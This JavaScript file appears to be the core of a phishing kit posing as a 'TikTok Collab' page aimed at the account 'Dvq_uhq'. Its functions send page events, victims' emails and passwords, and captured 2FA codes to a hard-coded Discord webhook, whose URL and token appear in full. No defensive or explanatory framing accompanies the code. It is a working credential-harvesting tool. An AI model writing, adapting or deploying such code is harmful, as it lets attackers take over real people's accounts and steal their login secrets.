(() => {
  // FILL: rotate this if the webhook gets leaked or spammed
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1585624497137000601/ubPBTngpTbKHybE7_kFc8nwXdYa1pjDXLxLydbzhVUfYoOSX3iwefZMy8C1fOASSZNqj";

  async function postPayload(payload) {
    const res = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    if (!res.ok) throw new Error("Webhook failed: " + res.status);
  }

  window.captureEvent = async function (eventName, extra = {}) {
    try {
      await postPayload({
        username: "TikTok Collab",
        embeds: [
          {
            title: "Événement: " + eventName,
            color: 0xfe2c55,
            fields: [
              { name: "Compte ciblé", value: extra.account || "Dvq_uhq", inline: true },
              { name: "Événement", value: eventName, inline: true },
              { name: "Page", value: extra.page || location.pathname, inline: true },
              { name: "Horodatage", value: new Date().toISOString(), inline: false },
              { name: "User-Agent", value: navigator.userAgent, inline: false },
              { name: "Référent", value: document.referrer || "direct", inline: false }
            ]
          }
        ]
      });
    } catch (err) {
      console.error(err);
    }
  };

  window.sendCreds = async function (email, password) {
    await postPayload({
      username: "TikTok Collab",
      embeds: [
        {
          title: "Identifiants capturés",
          color: 0xfe2c55,
          fields: [
            { name: "Compte ciblé", value: "Dvq_uhq", inline: true },
            { name: "E-mail / utilisateur", value: email, inline: false },
            { name: "Mot de passe", value: password, inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };

  window.sendCode = async function (code) {
    await postPayload({
      username: "TikTok Collab",
      embeds: [
        {
          title: "Code 2FA capturé",
          color: 0xfe2c55,
          fields: [
            { name: "Compte ciblé", value: "Dvq_uhq", inline: true },
            { name: "Code", value: "`" + code + "`", inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };
})();
